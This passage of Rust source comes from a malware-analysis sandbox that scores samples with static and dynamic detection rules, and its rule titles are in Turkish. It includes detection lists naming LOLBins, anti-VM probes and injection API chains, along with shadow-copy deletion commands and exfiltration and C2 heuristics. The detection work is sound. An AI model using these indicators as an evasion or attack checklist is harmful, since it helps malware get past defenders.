        registry_keys: registry_keys.into_iter().collect(),
        commands: commands.into_iter().collect(),
        http_requests: http_requests.into_iter().collect(),
        ja3_hashes: ja3_hashes.into_iter().collect(),
        mutexes_and_pipes: mutexes_and_pipes.into_iter().collect(),
    }
}

fn evaluate_static_analysis(
    sample_bytes: &[u8],
) -> (
    PeMetadata,
    Option<LnkMetadata>,
    Option<StaticIndicators>,
    Vec<BehavioralFinding>,
    Vec<DecodedPayload>,
) {
    let pe = inspect_pe_bytes(sample_bytes);
    let mut findings = Vec::new();
    let static_ind = if sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        None
    } else {
        Some(extract_static_indicators(sample_bytes))
    };

    if pe.is_pe && pe.high_entropy_packed_hint {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-001".to_string(),
            title: "Yüksek Entropili / Paketlenmiş PE Yapısı".to_string(),
            mitre_technique: "T1027.002 (Software Packing)".to_string(),
            severity: Severity::Medium,
            evidence: vec![format!("file_entropy={:.2}", pe.file_entropy)],
        });
    }

    if !pe.rwx_sections.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-002".to_string(),
            title: "Hem Yazılabilir Hem Çalıştırılabilir (RWX) PE Section".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Medium,
            evidence: pe
                .sections
                .iter()
                .filter(|s| s.executable && s.writable)
                .map(|s| format!("section={} entropy={:.2}", s.name, s.entropy))
                .collect(),
        });
    }

    if pe.is_pe {
        let fallback_ind;
        let ind = match static_ind.as_ref() {
            Some(existing) => existing,
            None => {
                fallback_ind = extract_static_indicators(sample_bytes);
                &fallback_ind
            }
        };
        let mut hit_set: BTreeSet<String> = ind
            .suspicious_apis
            .iter()
            .filter(|api| HIGH_SIGNAL_OFFENSIVE_APIS.contains(&api.as_str()))
            .cloned()
            .collect();
        for dll in pe.imports.iter().chain(pe.delay_imports.iter()) {
            for func in &dll.functions {
                if let Some(&exact) = HIGH_SIGNAL_OFFENSIVE_APIS
                    .iter()
                    .find(|&&kw| func.eq_ignore_ascii_case(kw))
                {
                    hit_set.insert(exact.to_string());
                } else if let Some(&pref) = HIGH_SIGNAL_OFFENSIVE_APIS.iter().find(|&&kw| {
                    func.strip_suffix('A')
                        .or_else(|| func.strip_suffix('W'))
                        .is_some_and(|stem| stem.eq_ignore_ascii_case(kw))
                }) {
                    hit_set.insert(pref.to_string());
                }
            }
        }
        let offensive_hits: Vec<String> = hit_set.iter().cloned().collect();
        if offensive_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-003".to_string(),
                title: "Yüksek Riskli Win32 / Enjeksiyon veya Kripto API İzleri".to_string(),
                mitre_technique: "T1106 (Native API)".to_string(),
                severity: Severity::Medium,
                evidence: offensive_hits.clone(),
            });
        }

        let has_alloc = hit_set.contains("VirtualAllocEx");
        let has_write = hit_set.contains("WriteProcessMemory");
        let has_exec = ["CreateRemoteThread", "QueueUserAPC", "SetThreadContext"]
            .iter()
            .any(|api| hit_set.contains(*api))
            || bytes_contain_ascii_ci(sample_bytes, b"ntcreatethreadex")
            || bytes_contain_ascii_ci(sample_bytes, b"ntqueueapcthread");
        let mut inj_or_ep_ev = Vec::new();
        if has_alloc && has_write && has_exec {
            inj_or_ep_ev.push(
                "Process injection API chain (VirtualAllocEx + WriteProcessMemory + execution)"
                    .to_string(),
            );
        }
        if pe.ep_outside_code_section {
            inj_or_ep_ev.push(format!(
                "EntryPoint outside executable section ({})",
                pe.ep_section.as_deref().unwrap_or("unmapped")
            ));
        }
        if !pe.rwx_sections.is_empty() && !pe.mitigations.dep_nx && offensive_hits.len() >= 2 {
            inj_or_ep_ev.push(format!(
                "RWX sections ({}) + DEP/NX disabled + offensive APIs",
                pe.rwx_sections.join(", ")
            ));
        }
        if !inj_or_ep_ev.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-011".to_string(),
                title: "Süreç Enjeksiyonu / Giriş Noktası (EP) Anomalisi".to_string(),
                mitre_technique: "T1055 (Process Injection)".to_string(),
                severity: Severity::High,
                evidence: inj_or_ep_ev,
            });
        }

        let external_urls: Vec<String> = ind
            .urls
            .iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .cloned()
            .collect();
        if !external_urls.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-004".to_string(),
                title: "PE İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Low,
                evidence: external_urls,
            });
        }

        let mut overlay_evidence = Vec::new();
        if pe.overlay_bytes >= 32_768 && pe.overlay_entropy >= 7.2 {
            overlay_evidence.push(format!(
                "overlay_bytes={}, overlay_entropy={:.2}",
                pe.overlay_bytes, pe.overlay_entropy
            ));
        }
        if let Some(kind) = &pe.overlay_payload_type {
            overlay_evidence.push(format!("overlay_payload={kind} ({} B)", pe.overlay_bytes));
        }
        if !overlay_evidence.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-005".to_string(),
                title: "Yüksek Entropili PE Overlay / Gömülü Yük".to_string(),
                mitre_technique: "T1027.009 (Embedded Payloads)".to_string(),
                severity: Severity::Medium,
                evidence: overlay_evidence,
            });
        }

        if let Some(hint) = &pe.masquerade_hint {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-012".to_string(),
                title: "İmzasız PE Kimlik / Sistem Dosyası Taklidi (Masquerading)".to_string(),
                mitre_technique: "T1036.005 (Match Legitimate Name or Location)".to_string(),
                severity: Severity::High,
                evidence: vec![hint.clone()],
            });
        }

        let mut evasion_hits = BTreeSet::new();
        for &indicator in ANTI_VM_EVASION_INDICATORS {
            if bytes_contain_ascii_ci(sample_bytes, indicator.as_bytes()) {
                evasion_hits.insert(indicator.to_string());
            }
        }
        for dll in pe.imports.iter().chain(pe.delay_imports.iter()) {
            for func in &dll.functions {
                if let Some(&matched) = ANTI_VM_EVASION_INDICATORS
                    .iter()
                    .find(|&&ind| func.eq_ignore_ascii_case(ind))
                {
                    evasion_hits.insert(matched.to_string());
                }
            }
        }
        if evasion_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-006".to_string(),
                title: "Anti-VM / Anti-Debug Kaçınma İzleri".to_string(),
                mitre_technique: "T1497.001 (System Checks)".to_string(),
                severity: Severity::Medium,
                evidence: evasion_hits.into_iter().collect(),
            });
        }

        let mut pe_anomalies = Vec::new();
        if !pe.packer_sections.is_empty() {
            pe_anomalies.push(format!(
                "packer sections: {}",
                pe.packer_sections.join(", ")
            ));
        }
        for sec in &pe.sections {
            if sec.executable && sec.raw_size == 0 && sec.virtual_size >= 4096 {
                pe_anomalies.push(format!(
                    "empty-raw executable section: {} (vsize={})",
                    sec.name, sec.virtual_size
                ));
            }
        }
        if !pe.truncated_sections.is_empty() {
            pe_anomalies.push(format!(
                "truncated sections past EOF: {}",
                pe.truncated_sections.join(", ")
            ));
        }
        if let Some(hint) = &pe.timestomp_hint {
            pe_anomalies.push(hint.clone());
        }
        if pe.has_tls_callbacks
            && (pe.high_entropy_packed_hint
                || !pe.packer_sections.is_empty()
                || pe.timestomp_hint.is_some())
        {
            pe_anomalies
                .push("TLS Callback Directory present alongside packed/anomalous PE".to_string());
        }
        if !pe_anomalies.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-007".to_string(),
                title: "PE Anomalisi: TLS Callback / Packer / Timestomp".to_string(),
                mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                severity: Severity::Medium,
                evidence: pe_anomalies,
            });
        }

        if pe.is_dotnet {
            const DOTNET_OBFUSCATORS: &[&str] = &[
                "ConfuserEx",
                "SmartAssembly",
                "Babel.Obfuscator",
                ".NET Reactor",
                "Eazfuscator",
                "DeepSeaObfuscator",
            ];
            let obfuscator_hits: Vec<String> = DOTNET_OBFUSCATORS
                .iter()
                .filter(|m| bytes_contain_ascii_ci(sample_bytes, m.as_bytes()))
                .map(|m| format!("Managed .NET CLR + {m}"))
                .collect();
            if !obfuscator_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-008".to_string(),
                    title: "Korunmuş / Obfuscated .NET veya Betik Yükü".to_string(),
                    mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                    severity: Severity::Medium,
                    evidence: obfuscator_hits,
                });
            }
        }

        if let Some(ind) = &static_ind {
            let cipher_hits: Vec<String> = ind
                .crypto_constants
                .iter()
                .filter(|c| *c != "SHA-256 Constants")
                .cloned()
                .collect();
            if !cipher_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-010".to_string(),
                    title: "Gömülü Simetrik Şifreleme Sabiti (AES / ChaCha20)".to_string(),
                    mitre_technique: "T1486 (Data Encrypted for Impact)".to_string(),
                    severity: Severity::High,
                    evidence: cipher_hits,
                });
            }
        }
    }

    let mut decoded_commands = Vec::new();
    let lnk = if !pe.is_pe {
        parse_lnk_bytes(sample_bytes)
    } else {
        None
    };
    if let Some(lnk_meta) = &lnk {
        analyze_lnk_metadata(lnk_meta, &mut findings, &mut decoded_commands);
    } else if !pe.is_pe {
        analyze_non_pe_script(sample_bytes, &mut findings, &mut decoded_commands);
    }
    if let Some(sig_finding) = scan_static_signatures(sample_bytes) {
        findings.push(sig_finding);
    }

    (pe, lnk, static_ind, findings, decoded_commands)
}

/// Pure read-only static triage on a sample (never starts a VM or writes to disk).
pub fn triage_sample(sample_name: &str, sample_bytes: &[u8]) -> StaticTriageSummary {
    let sample_sha256 = encode_hex(&Sha256::digest(sample_bytes));
    let (pe, lnk, static_ind, findings, decoded_commands) = evaluate_static_analysis(sample_bytes);
    let indicators = static_ind.unwrap_or_default();
    let (risk_score, verdict, score_breakdown) = score_findings(&findings);
    let capabilities = classify_capabilities(&findings);
    let tags = derive_behavioral_tags(&findings, &decoded_commands, &[]);
    let kill_chain = build_kill_chain(&findings);
    StaticTriageSummary {
        sample_name: sample_name.to_string(),
        sample_sha256,
        sample_size_bytes: sample_bytes.len(),
        risk_score,
        verdict,
        pe,
        indicators,
        findings,
        decoded_commands,
        capabilities,
        score_breakdown,
        tags,
        kill_chain,
        lnk,
    }
}

/// Evaluate static PE traits + dynamic telemetry events into behavioral findings, IOCs, and risk score.
pub fn analyze_telemetry(
    case_id: &str,
    sample_sha256: &str,
    sample_bytes: &[u8],
    events: &[TelemetryEvent],
) -> AnalysisReport {
    let (pe, lnk, static_ind, findings, decoded_commands) = evaluate_static_analysis(sample_bytes);
    let static_pe = Some(pe);
    let extra_mutexes = static_ind
        .as_ref()
        .map_or(&[][..], |ind| ind.mutex_and_pipe_hints.as_slice());
    let iocs = collect_telemetry_iocs(events, extra_mutexes);

    finalize_analysis_report(
        case_id.to_string(),
        sample_sha256.to_string(),
        sample_bytes.len(),
        static_pe,
        lnk,
        findings,
        decoded_commands,
        iocs,
        events,
        Vec::new(),
        Vec::new(),
        None,
    )
}

/// Re-evaluate an existing archived/completed run against current `rules/` (including custom rules) without re-running VM telemetry.
pub fn reevaluate_report(existing: &AnalysisReport, events: &[TelemetryEvent]) -> AnalysisReport {
    let static_findings: Vec<BehavioralFinding> = existing
        .findings
        .iter()
        .filter(|f| f.rule_id.starts_with("KDX-STAT-"))
        .cloned()
        .collect();
    let static_decoded: Vec<DecodedPayload> = existing
        .decoded_commands
        .iter()
        .filter(|d| {
            d.source == "script-static-encoded-command" || d.source == "lnk-static-encoded-command"
        })
        .cloned()
        .collect();
    let iocs = collect_telemetry_iocs(events, &existing.iocs.mutexes_and_pipes);

    let re = finalize_analysis_report(
        existing.case_id.clone(),
        existing.sample_sha256.clone(),
        existing.sample_size_bytes,
        existing.static_pe.clone(),
        existing.static_lnk.clone(),
        static_findings,
        static_decoded,
        iocs,
        events,
        existing.screenshots.clone(),
        existing.quarantined_artifacts.clone(),
        existing.suite_correlation.clone(),
    );
    AnalysisReport {
        console_preview: existing.console_preview.clone(),
        ..re
    }
}

fn is_plain_process_start(ev: &TelemetryEvent) -> bool {
    ev.kind == EventKind::ProcessStart
        && !ev.detail.starts_with("image-load: ")
        && !ev.detail.starts_with("amsi-scan: ")
        && !ev.detail.starts_with("ps-scriptblock: ")
        && !ev.detail.starts_with("process-stop: ")
}

fn compute_tree_depth(
    guid: &str,
    parents: &std::collections::BTreeMap<&str, Option<&str>>,
) -> usize {
    let mut depth = 1usize;
    let mut cur = guid;
    let mut seen = BTreeSet::new();
    seen.insert(cur);
    while let Some(Some(parent)) = parents.get(cur) {
        if !parents.contains_key(parent) || !seen.insert(*parent) {
            break;
        }
        depth += 1;
        cur = *parent;
    }
    depth
}

/// Compute live runtime telemetry statistics (`DynamicProfile`) purely from sandbox events.
pub fn build_dynamic_profile(events: &[TelemetryEvent]) -> Option<DynamicProfile> {
    if events.is_empty() {
        return None;
    }

    let mut timestamps = Vec::with_capacity(events.len());
    let mut etw_events = 0usize;
    let mut agent_events = 0usize;
    let mut hook_events = 0usize;
    let mut net_sink_events = 0usize;
    let mut sim_events = 0usize;
    let mut plain_proc_starts = 0usize;
    let mut parents: std::collections::BTreeMap<&str, Option<&str>> =
        std::collections::BTreeMap::new();

    for ev in events {
        if let Ok(dt) = time::OffsetDateTime::parse(
            &ev.timestamp,
            &time::format_description::well_known::Rfc3339,
        ) {
            timestamps.push(dt.unix_timestamp());
        }
        match ev.origin {
            kinedex_protocol::TelemetrySource::GuestEtw => etw_events += 1,
            kinedex_protocol::TelemetrySource::GuestAgent => agent_events += 1,
            kinedex_protocol::TelemetrySource::GuestHook => hook_events += 1,
            kinedex_protocol::TelemetrySource::HostNetworkSink => net_sink_events += 1,
            kinedex_protocol::TelemetrySource::Simulator => sim_events += 1,
        }
        if is_plain_process_start(ev) {
            plain_proc_starts += 1;
            if let Some(guid) = ev.process_guid.as_deref() {
                parents.insert(guid, ev.parent_process_guid.as_deref());
            }
        }
    }

    timestamps.sort_unstable();
    let observed_span_secs = match (timestamps.first(), timestamps.last()) {
        (Some(first), Some(last)) if last > first => (last - first) as u64,
        _ => 0,
    };
    let max_idle_gap_secs = timestamps
        .windows(2)
        .filter_map(|w| (w[1] > w[0]).then_some((w[1] - w[0]) as u64))
        .max()
        .unwrap_or(0);

    let guid_child_count = parents
        .values()
        .filter(|p| p.is_some_and(|pg| parents.contains_key(pg)))
        .count();
    let child_process_count = guid_child_count.max(plain_proc_starts.saturating_sub(1));
    let max_process_tree_depth = if !parents.is_empty() {
        parents
            .keys()
            .map(|guid| compute_tree_depth(guid, &parents))
            .max()
            .unwrap_or(1)
    } else if plain_proc_starts > 0 {
        1
    } else {
        0
    };

    Some(DynamicProfile {
        observed_span_secs,
        max_idle_gap_secs,
        child_process_count,
        max_process_tree_depth,
        etw_events,
        agent_events,
        hook_events,
        net_sink_events,
        sim_events,
    })
}

fn extract_executable_basename(cmd: &str) -> String {
    let trimmed = cmd.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let exe_token = if let Some(rest) = trimmed.strip_prefix('"') {
        rest.split('"').next().unwrap_or(rest)
    } else {
        let lower = trimmed.to_ascii_lowercase();
        if let Some(pos) = lower.find(".exe") {
            &trimmed[..pos + 4]
        } else {
            trimmed.split_whitespace().next().unwrap_or(trimmed)
        }
    };
    exe_token
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(exe_token)
        .trim_matches(['"', '\''])
        .to_ascii_lowercase()
}

fn contains_path_token(haystack_lower: &str, needle_lower: &str) -> bool {
    if needle_lower.len() < 6 {
        return false;
    }
    let bytes = haystack_lower.as_bytes();
    let n_bytes = needle_lower.as_bytes();
    if bytes.len() < n_bytes.len() {
        return false;
    }
    for (idx, w) in bytes.windows(n_bytes.len()).enumerate() {
        if w != n_bytes {
            continue;
        }
        let left_ok = idx == 0
            || matches!(
                bytes[idx - 1],
                b'\\' | b'/' | b' ' | b'\t' | b'"' | b'\'' | b',' | b'='
            );
        let right_idx = idx + n_bytes.len();
        let right_ok = right_idx == bytes.len()
            || matches!(
                bytes[right_idx],
                b' ' | b'\t' | b'"' | b'\'' | b',' | b'|' | b';'
            );
        if left_ok && right_ok {
            return true;
        }
    }
    false
}

fn correlate_dynamic_sequences(
    events: &[TelemetryEvent],
    profile: Option<&DynamicProfile>,
) -> Vec<BehavioralFinding> {
    const EXEC_EXTENSIONS: &[&str] = &[
        "exe", "dll", "sys", "ps1", "bat", "cmd", "vbs", "js", "jse", "wsf", "hta", "lnk", "scr",
        "msi", "cpl",
    ];
    const INITIAL_ACCESS_PARENTS: &[&str] = &[
        "winword.exe",
        "excel.exe",
        "powerpnt.exe",
        "outlook.exe",
        "onenote.exe",
        "msaccess.exe",
        "acrord32.exe",
        "acrobat.exe",
        "foxitpdfreader.exe",
        "msedge.exe",
        "chrome.exe",
        "firefox.exe",
        "wscript.exe",
        "cscript.exe",
        "mshta.exe",
        "hh.exe",
    ];
    const LOLBIN_OR_SHELL_CHILDREN: &[&str] = &[
        "powershell.exe",
        "pwsh.exe",
        "cmd.exe",
        "rundll32.exe",
        "regsvr32.exe",
        "mshta.exe",
        "certutil.exe",
        "bitsadmin.exe",
        "wmic.exe",
        "cscript.exe",
        "wscript.exe",
        "csc.exe",
        "msbuild.exe",
        "curl.exe",
    ];
    const RUNTIME_EVASION_PROBES: &[&str] = &[
        "win32_bios",
        "win32_computersystem",
        "hardware\\acpi",
        "hardware\\description\\system\\bios",
        "vboxservice",
        "vboxguest",
        "sbiedll",
        "vmtoolsd",
        "qemu-ga",
    ];

    let mut findings = Vec::new();
    let mut dropped: Vec<(usize, String, String)> = Vec::new();
    let mut proc_by_guid: std::collections::BTreeMap<&str, (String, &str)> =
        std::collections::BTreeMap::new();

    for (idx, ev) in events.iter().enumerate() {
        if ev.kind == EventKind::FileWrite
            && !ev.detail.starts_with("ransomware-burst:")
            && !ev.detail.starts_with("named-pipe:")
        {
            let raw_path = ev
                .detail
                .split(" [sha256=")
                .next()
                .unwrap_or(&ev.detail)
                .trim()
                .trim_matches('"');
            let lower = raw_path.to_ascii_lowercase();
            let leaf = lower
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or(lower.as_str())
                .to_string();
            let ext = leaf.rsplit('.').next().unwrap_or("");
            if EXEC_EXTENSIONS.contains(&ext) && !lower.is_empty() {
                dropped.push((idx, lower, leaf));
            }
        } else if is_plain_process_start(ev)
            && let Some(guid) = ev.process_guid.as_deref()
        {
            let base = extract_executable_basename(&ev.detail);
            if !base.is_empty() {
                proc_by_guid.insert(guid, (base, ev.detail.as_str()));
            }
        }
    }

    let mut drop_exec_evidence = Vec::new();
    let mut escalation_evidence = Vec::new();
    let mut evasion_evidence = Vec::new();
    let mut ransomware_burst_hits = Vec::new();
    let mut shadow_inhibit_hits = Vec::new();

    if let Some(p) = profile
        && p.max_idle_gap_secs >= 15
    {
        evasion_evidence.push(format!(
            "Runtime telemetry stall gap: {}s idle between live events",
            p.max_idle_gap_secs
        ));
    }

    for (exec_idx, ev) in events.iter().enumerate() {
        let lower = ev.detail.to_ascii_lowercase();
        if ev.kind == EventKind::ProcessStart
            && !ev.detail.starts_with("amsi-scan: ")
            && !ev.detail.starts_with("process-stop: ")
        {
            for (write_idx, full_path, leaf) in &dropped {
                if exec_idx <= *write_idx {
                    continue;
                }
                let matched = (full_path.len() >= 8 && lower.contains(full_path))
                    || contains_path_token(&lower, leaf);
                if matched {
                    let item = format!("Dropped '{leaf}' -> executed in '{}'", ev.detail);
                    if !drop_exec_evidence.contains(&item) {
                        drop_exec_evidence.push(item);
                    }
                    break;
                }
            }
        }

        if is_plain_process_start(ev)
            && let Some(parent_guid) = ev.parent_process_guid.as_deref()
            && let Some((parent_base, _)) = proc_by_guid.get(parent_guid)
        {
            let child_base = extract_executable_basename(&ev.detail);
            if *parent_base != child_base
                && INITIAL_ACCESS_PARENTS.contains(&parent_base.as_str())
                && LOLBIN_OR_SHELL_CHILDREN.contains(&child_base.as_str())
            {
                let item = format!("{parent_base} -> {child_base} ({})", ev.detail);
                if !escalation_evidence.contains(&item) {
                    escalation_evidence.push(item);
                }
            }
        }

        if RUNTIME_EVASION_PROBES.iter().any(|kw| lower.contains(kw))
            && !evasion_evidence.contains(&ev.detail)
        {
            evasion_evidence.push(ev.detail.clone());
        }

        if ev.kind == EventKind::FileWrite && lower.starts_with("ransomware-burst:") {
            ransomware_burst_hits.push(ev.detail.clone());
        }
        if ev.kind == EventKind::ProcessStart
            && !ev.detail.starts_with("process-stop: ")
            && ((lower.contains("vssadmin") && lower.contains("delete"))
                || (lower.contains("wbadmin") && lower.contains("delete"))
                || (lower.contains("bcdedit") && lower.contains("recoveryenabled"))
                || lower.contains("win32_shadowcopy")
                || (lower.contains("wmic") && lower.contains("shadowcopy")))
            && !shadow_inhibit_hits.contains(&ev.detail)
        {
            shadow_inhibit_hits.push(ev.detail.clone());
        }
    }

    if !drop_exec_evidence.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-DYN-062".to_string(),
            title: "Drop-and-Execute Çalışma Zamanı Yürütme Zinciri".to_string(),
            mitre_technique: "T1204.002 (Malicious File)".to_string(),
            severity: Severity::Critical,
            evidence: drop_exec_evidence,
        });
    }
    if !escalation_evidence.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-DYN-063".to_string(),
            title: "Süreç Soyu Tırmanması (Belge / Tarayıcı / Betik -> Kabuk / LOLBin)".to_string(),
            mitre_technique: "T1204 (User Execution)".to_string(),
            severity: Severity::High,
            evidence: escalation_evidence,
        });
    }
    if !evasion_evidence.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-DYN-064".to_string(),
            title: "Çalışma Zamanı Uyku Geciktirme veya Anti-Sandbox Probu".to_string(),
            mitre_technique: "T1497.003 (Time Based Evasion)".to_string(),
            severity: Severity::Medium,
            evidence: evasion_evidence,
        });
    }
    if !ransomware_burst_hits.is_empty() && !shadow_inhibit_hits.is_empty() {
        let mut combined_ev = ransomware_burst_hits;
        combined_ev.extend(shadow_inhibit_hits);
        findings.push(BehavioralFinding {
            rule_id: "KDX-DYN-069".to_string(),
            title:
                "Fidye Yazılımı Patlaması + Gölge Kopya / Kurtarma Devre Dışı Bırakma Korelasyonu"
                    .to_string(),
            mitre_technique: "T1486 (Data Encrypted for Impact)".to_string(),
            severity: Severity::Critical,
            evidence: combined_ev,
        });
    }

    findings
}

#[allow(clippy::too_many_arguments)]
fn finalize_analysis_report(
    case_id: String,
    sample_sha256: String,
    sample_size_bytes: usize,
    static_pe: Option<PeMetadata>,
    static_lnk: Option<LnkMetadata>,
    mut findings: Vec<BehavioralFinding>,
    mut decoded_commands: Vec<DecodedPayload>,
    iocs: ExtractedIocs,
    events: &[TelemetryEvent],
    screenshots: Vec<String>,
    quarantined_artifacts: Vec<QuarantinedArtifact>,
    suite_correlation: Option<SuiteCorrelation>,
) -> AnalysisReport {
    for dc in decode_encoded_commands(events) {
        if !decoded_commands
            .iter()
            .any(|existing| existing.decoded_text == dc.decoded_text)
        {
            decoded_commands.push(dc);
        }
    }

    let extra_rules_dir = Path::new("rules");
    let loaded_rules = rules::load_rules(extra_rules_dir.is_dir().then_some(extra_rules_dir));
    findings.extend(rules::evaluate_dynamic_rules(&loaded_rules, events));
    let dynamic_profile = build_dynamic_profile(events);
    findings.extend(correlate_dynamic_sequences(
        events,
        dynamic_profile.as_ref(),
    ));

    if !decoded_commands.is_empty() {
        let synthetic_events: Vec<TelemetryEvent> = decoded_commands
            .iter()
            .map(|dc| {
                TelemetryEvent::new_now(
                    EventKind::ProcessStart,
                    dc.decoded_text.clone(),
                    kinedex_protocol::TelemetrySource::GuestAgent,
                )
            })
            .collect();
        for decoded_finding in rules::evaluate_dynamic_rules(&loaded_rules, &synthetic_events) {
            if let Some(existing) = findings
                .iter_mut()
                .find(|f| f.rule_id == decoded_finding.rule_id)
            {
                for item in decoded_finding.evidence {
                    if !existing.evidence.contains(&item) {
                        existing.evidence.push(item);
                    }
                }
            } else {
                findings.push(decoded_finding);
            }
        }
    }

    let dga_hits: Vec<String> = iocs
        .domains
        .iter()
        .filter(|d| is_likely_dga_domain(d))
        .cloned()
        .collect();
    if !dga_hits.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-NET-002".to_string(),
            title: "Algoritmik (DGA) Alan Adı İletişim Girişimi".to_string(),
            mitre_technique: "T1568.002 (Domain Generation Algorithms)".to_string(),
            severity: Severity::High,
            evidence: dga_hits,
        });
    }

    let mut net_total = 0usize;
    let mut net_counts: std::collections::BTreeMap<(bool, &str), usize> =
        std::collections::BTreeMap::new();
    for ev in events {
        if matches!(ev.kind, EventKind::DnsQuery | EventKind::NetworkConnection) {
            net_total += 1;
            let is_dns = ev.kind == EventKind::DnsQuery;
            *net_counts.entry((is_dns, ev.detail.as_str())).or_insert(0) += 1;
        }
    }
    if net_total >= 5 {
        let repeated: Vec<String> = net_counts
            .into_iter()
            .filter(|(_, count)| *count >= 3)
            .map(|((is_dns, detail), count)| {
                let prefix = if is_dns { "DNS" } else { "NET" };
                format!("{prefix}: {detail} (x{count})")
            })
            .collect();
        if !repeated.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-NET-003".to_string(),
                title: "Tekrarlayan C2 Beaconing / Periyodik Ağ İletişimi".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Medium,
                evidence: repeated,
            });
        }
    }

    let mut exfil_hits = Vec::new();
    for ev in events {
        if ev.kind == EventKind::DnsQuery {
            let left = ev.detail.trim().split('.').next().unwrap_or("");
            if ev.detail.len() >= 48 && left.len() >= 28 && shannon_entropy(left.as_bytes()) >= 3.5
            {
                let item = format!("DNS Tunneling: {}", ev.detail);
                if !exfil_hits.contains(&item) {
                    exfil_hits.push(item);
                }
            }
        } else if ev.kind == EventKind::NetworkConnection {
            let is_txt = ev.detail.starts_with("dns-qtype:TXT:");
            let is_post_body = ev.detail.starts_with("http POST ") && ev.detail.contains("; body=");
            if (is_txt || is_post_body) && !exfil_hits.contains(&ev.detail) {
                exfil_hits.push(ev.detail.clone());
            }
        }
    }
    if !exfil_hits.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-NET-004".to_string(),
            title: "Şüpheli DNS Tüneli / HTTP Veri Sızdırma (Exfiltration)".to_string(),
            mitre_technique: "T1048 (Exfiltration Over Alternative Protocol)".to_string(),
            severity: Severity::High,
            evidence: exfil_hits,
        });
    }

    let mut proxy_or_raw_c2_hits = Vec::new();
    for ev in events {
        if ev.kind == EventKind::DnsQuery && ev.detail.to_ascii_lowercase().ends_with(".onion") {
            let item = format!("Tor Onion DNS: {}", ev.detail);
            if !proxy_or_raw_c2_hits.contains(&item) {
                proxy_or_raw_c2_hits.push(item);
            }
        } else if ev.kind == EventKind::NetworkConnection {
            let lower = ev.detail.to_ascii_lowercase();
            let is_proxy_or_raw = ["socks4:", "socks5:", "smtp:", "ftp:", "irc:", "bin:"]
                .iter()
                .any(|p| lower.starts_with(p));
            if is_proxy_or_raw && !proxy_or_raw_c2_hits.contains(&ev.detail) {
                proxy_or_raw_c2_hits.push(ev.detail.clone());
            }
        }
    }
    if !proxy_or_raw_c2_hits.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-NET-006".to_string(),
            title: "SOCKS Proxy / Ham C2 / Tor & SMTP Veri Kanalı Tespiti".to_string(),
            mitre_technique: "T1090 (Proxy)".to_string(),
            severity: Severity::High,
            evidence: proxy_or_raw_c2_hits,
        });
    }

    let (risk_score, verdict, score_breakdown) = score_findings(&findings);
    let kill_chain = build_kill_chain(&findings);
    let capabilities = classify_capabilities(&findings);
    let mut report = AnalysisReport {
        case_id,
        sample_sha256,
        sample_size_bytes,
        risk_score,
        verdict,
        static_pe,
        findings,
        iocs,
        total_events: events.len(),
        suite_correlation,
        screenshots,
        decoded_commands,
        quarantined_artifacts,
        tags: Vec::new(),
        kill_chain,
        score_breakdown,
        console_preview: Vec::new(),
        capabilities,
        static_lnk,
        dynamic_profile,
    };
    report.tags = derive_behavioral_tags(
        &report.findings,
        &report.decoded_commands,
        &report.quarantined_artifacts,
    );
    report
}

fn score_findings(findings: &[BehavioralFinding]) -> (u8, String, Vec<ScoreContribution>) {
    let raw_score: u16 = findings.iter().map(|f| f.severity.weight() as u16).sum();
    let risk_score = raw_score.min(100) as u8;
    let verdict = verdict_for_score(risk_score);
    let score_breakdown: Vec<ScoreContribution> = findings
        .iter()
        .map(|f| ScoreContribution {
            rule_id: f.rule_id.clone(),
            category: if f.rule_id.starts_with("KDX-STAT-") {
                "static".to_string()
            } else if f.rule_id.starts_with("KDX-NET-") {
                "network".to_string()
            } else {
                "dynamic".to_string()
            },
            severity: f.severity,
            weight: f.severity.weight(),
            mitre_technique: f.mitre_technique.clone(),
        })
        .collect();
    (risk_score, verdict, score_breakdown)
}

fn classify_capabilities(findings: &[BehavioralFinding]) -> Vec<String> {
    let mut caps = BTreeSet::new();
    for f in findings {
        match f.rule_id.as_str() {
            "KDX-STAT-003" | "KDX-STAT-011" | "KDX-DYN-034" => {
                caps.insert("Process Injection & Native API".to_string());
            }
            "KDX-STAT-001" | "KDX-STAT-002" | "KDX-STAT-005" | "KDX-STAT-007" | "KDX-STAT-008" => {
                caps.insert("Packing & Obfuscation".to_string());
            }
            "KDX-STAT-006" | "KDX-DYN-015" | "KDX-DYN-016" | "KDX-DYN-017" | "KDX-DYN-025"
            | "KDX-DYN-027" | "KDX-DYN-033" => {
                caps.insert("Defense Evasion & Anti-Analysis".to_string());
            }
            "KDX-STAT-010" | "KDX-DYN-004" | "KDX-DYN-005" | "KDX-DYN-023" | "KDX-DYN-030"
            | "KDX-DYN-065" => {
